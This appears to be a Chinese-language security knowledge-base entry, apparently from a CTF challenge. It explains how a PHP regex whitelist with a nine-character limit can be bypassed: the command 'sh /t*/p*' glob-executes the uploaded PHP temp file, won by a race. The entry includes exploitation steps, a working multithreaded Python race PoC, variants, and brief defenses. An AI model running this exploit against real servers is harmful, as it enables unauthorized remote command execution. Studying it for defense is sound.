---
id: web-php-rce-regex-whitelist-sh-glob-tmp-upload-race
title: 命令白名单 ^[a-zA-Z]+ [0-9a-zA-Z/*]+$ 且长度≤9 的绕过：busybox sh /t*/p* 用 glob 执行 PHP 上传临时文件（并发条件竞争）
type: scenario
domain: web
path: web/php/rce
technique: php-regex-whitelist-sh-glob-tmp-upload-race
tags:
- php
- rce
- command-injection
- whitelist-bypass
- glob
- temp-file
- file-upload
- race-condition
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1390
  verified_at: '2026-12-19T17:56:11+08:00'
  notes: 已对照原文与截图核对：QUERY_STRING parse_str 变量注入、action=cmd 分支 strlen>9 die、pat1 禁止 [0-9a-zA-Z /*] 以外字符、pat2 ^[a-zA-Z]+ [0-9a-zA-Z/*]+$、busybox 前缀 system 执行、payload sh /t*/p*（9 字符）、files 上传临时文件 /tmp/phpXXXXXX 与 0<br>1<br> 响应判定均与原文一致；卡片标题/别名/正文不含比赛名与题目名。原文为题目源码，无受影响版本，未设 affected_versions。dedup 复查：既有 glob 临时文件卡为 ^[./*t ]+$ 白名单/shell_exec/点 source 及字符类 [@-[] 变体，本条正则格式与长度≤9、busybox sh 触发条件与 PoC 明显不同，dedup_review 理由成立，保留。
url: /docs/web/php/rce/web-php-rce-regex-whitelist-sh-glob-tmp-upload-race/
draft: false
kb_aliases:
- sh /t*/p*
- 长度限制 9 的 glob 绕过
- busybox sh 临时文件执行
- PHP 上传临时文件条件竞争
- 命令白名单 glob 临时文件
---

# 一句话结论

源码把 `cmd` 限制为长度 ≤9、只含 `[0-9a-zA-Z /*]`、且必须匹配 `^[a-zA-Z]+ [0-9a-zA-Z\/\*]+$`，再拼接为 `"busybox ".$cmd` 交给 `system()`；用 9 字符 payload `sh /t*/p*` 即可通过正则——shell glob 把 `/t*/p*` 展开为 `/tmp/phpXXXXXX`（PHP 上传的临时文件，文件名以 `php` 开头），`busybox sh` 把该临时文件内容当作 shell 脚本执行，从而在不出现禁止字符的前提下执行任意命令（并发多线程同时上传与触发，利用临时文件存在的窗口）。

# 原理

- **白名单与长度**：`is_string($cmd)`、`strlen($cmd)>9` 直接 die；`preg_match("/[^0-9a-zA-Z \/\*]/", $cmd)` 禁止除字母数字、空格、`/`、`*` 以外的字符；`preg_match("/^[a-zA-Z]+ [0-9a-zA-Z\/\*]+$/", $cmd)` 强制格式为「字母命令词 + 空格 + 字母数字/斜杠/星号」。它放行了 `*` 和 `/`（glob），但 9 字符上限只够写「2 字母命令 + 空格 + 6 字符参数」。
- **PHP 上传临时文件**：文件上传时 PHP 把 multipart 内容先写入 `upload_tmp_dir`（默认 `/tmp`）下的 `phpXXXXXX`（`php` 前缀 + 6 位随机字符）临时文件，请求处理期间存在、请求结束才删除。上传内容完全由攻击者控制，可以是 shell 脚本。
- **glob 展开**：`sh /t*/p*` 中的 `/t*` 匹配 `/tmp`，`p*` 匹配 `/tmp` 下以 `p` 开头的条目（即 `/tmp/phpXXXXXX`）；`/t*/p*` 恰好 6 个字符，整条 `sh /t*/p*` 共 9 字符并通过正则。前导词 `sh` 满足 `[a-zA-Z]+`，被 `busybox ` 前缀后为 `busybox sh /tmp/phpXXXXXX`。
- **为什么执行的是上传内容**：`busybox sh <文件>` 读取该文件并按 shell 脚本执行；本次请求（或并发请求）上传的临时文件内容为 `cat /var/www/html/index.php` 等命令，直接被运行，请求响应里出现命令输出。
- **条件竞争**：临时文件只在请求处理期间存在；脚本开多线程并发地 POST（每个请求同时带 `params` 的 `cmd=sh /t*/p*` 与 `files` 上传），使执行 glob 的时刻与 `/tmp/phpXXXXXX` 存在窗口重叠，提高命中率；响应不再是 `0<br>1<br>`（正则计数回显）即说明命令已执行。
- **为什么正则没用**：白名单没有禁止 `/` 与 `*` 这两个 glob 元字符，也没有限制参数必须是「安全的命令」；攻击者用「让 shell 自己展开文件名」的方式把不受正则约束的临时文件变成命令执行对象。

# 触发条件

- 存在把用户输入拼进 `system`/`shell_exec` 等命令函数的入口，且有正则白名单（允许 `/`、`*` 等 glob 字符）与长度限制。
- 同一应用/busybox 环境允许文件上传，PHP 使用默认临时目录（`/tmp/phpXXXXXX`），且上传与命令执行可由同一请求（或并发请求）触发。
- shell 支持路径名 glob（`sh`/`busybox sh`）。
- 攻击者可在 HTTP 层面并发发送大量带 multipart 文件的请求。

# 利用步骤

1. 读源码确认 `action=cmd` 分支的三个条件（长度 ≤9、字符集 `[0-9a-zA-Z /*]`、格式 `^[a-zA-Z]+ [空格][0-9a-zA-Z/*]+$`）以及 `$c = "busybox ".$cmd; system($c);`。
2. 用 `cmd=ls /h*/*`（8 字符）之类 payload 探测文件系统，发现 `readflag` 等目标；但直接 `busybox /h*/r*` 不满足格式/长度。
3. 确定利用 PHP 上传临时文件：在 POST 中同时上传一个内容为 shell 命令的文件（如 `cat /var/www/html/index.php`），并提交 `cmd=sh /t*/p*`（9 字符）。
4. 多线程并发请求：每个线程 `requests.post(url, params={"action":"cmd","cmd":"sh /t*/p*"}, files={"hhh":"<shell 命令>"})`；shell 将 `/t*/p*` 展开到 `/tmp/phpXXXXXX` 并 `sh` 执行其中命令。
5. 判定成功：响应除 `0<br>1<br>`（count1、count2 的回显）外出现命令输出即命中；把上传内容换成执行 readflag 的命令即可取结果。

# PoC

```python
import requests, threading, os

url = "http://<target>:<port>"
payload = "sh /t*/p*"                      # 9 字符，满足 ^[a-zA-Z]+ [0-9a-zA-Z/*]+$
assert len(payload) < 10
params = {"action": "cmd", "cmd": payload}
files = {"hhh": "cat /var/www/html/index.php"}   # 上传内容 = 要被 sh 执行的脚本

def go():
    r = requests.post(url, params=params, files=files)
    if "0<br>1<br>" != r.text:              # count1=0 count2=1 时为“正常”响应
        print(r.text)                        # 出现命令输出即成功
        os._exit(0)

while True:
    t = threading.Thread(target=go)
    t.start()
```

```text
# 典型请求
POST /?action=cmd&cmd=sh+/t*/p*  (multipart)
--hhh
cat /var/www/html/index.php
---
# 服务端实际执行：busybox sh /tmp/phpXXXXXX
```

# 变体与关联

- 变体：把 `sh` 换成 `.`（source）也可（`. /t*/p*` 同样 9 字符）；glob 可换 `p*` 以外的 `/t*/????????` 或字符类 `[@-[]`（当过滤禁字母/限制不同时）。
- 变体：若长度限制更紧，可用 `/t*/p*`（8 字符）配单字符命令；若命令词被限制只能单个字母，可试 `x`/`a` 等存在的内建或 bin 链接。
- 关联：[[web-php-rce-regex-whitelist-glob-tmp-upload-exec]]（白名单 `^[./*t ]+$` 下 `. /t*/*` source 临时文件，先例原语）、[[web-php-rce-command-glob-tmp-upload-charclass-source]]（`[@-[]` 字符类匹配随机名）、[[web-php-rce-eval-no-alnum-shorttag-backtick-glob-tmp-upload]]（eval 无字母数字 + 反引号 + 短标签）、[[ctf-web-phpinfo-lfi-tmp-upload-buffer-window-race]]（phpinfo/LFI 临时文件竞争）。
- 边界：禁用文件上传（`file_uploads=0`）或自定义 upload_tmp_dir 且不可猜；`system`/`shell_exec` 被禁；shell 禁止 glob（`set -f`）；`open_basedir` 不影响 shell 命令但会限制 PHP 文件函数。

# 检测与防御

- 修复：不要用正则白名单防命令注入（`*`、`/` 足以通过 shell glob 逃逸）；禁止把用户输入拼进 `system`/`shell_exec`，改用参数数组白名单映射（如固定命令表 + `escapeshellarg`）。
- 加固：`disable_functions` 禁用 `system`/`shell_exec`/`exec`/`passthru`；生产环境关闭 file_uploads 或限制上传目录权限；`open_basedir` 兜底。
- 检测：请求参数含 `*`、`?`、`[` 等 glob 元字符且与 `sh`/`.`/`busybox` 等词共存；短 cmd 参数触发 system 的日志；/tmp 下 `phpXXXXXX` 被 shell 读取的审计。
